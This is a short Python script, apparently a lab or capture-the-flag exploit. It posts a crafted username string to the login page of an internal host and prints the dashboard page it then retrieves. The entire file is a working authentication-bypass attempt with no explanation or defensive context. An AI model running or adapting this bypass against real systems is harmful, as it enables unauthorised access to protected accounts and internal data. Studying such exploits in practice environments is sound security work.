#!/usr/bin/env python3
import requests

session = requests.Session()
session.post(
    "http://internal.ecorp.epi/",
    data={"username": "%032dintrauser"}
)
print(session.get("http://internal.ecorp.epi/dashboard.php").text)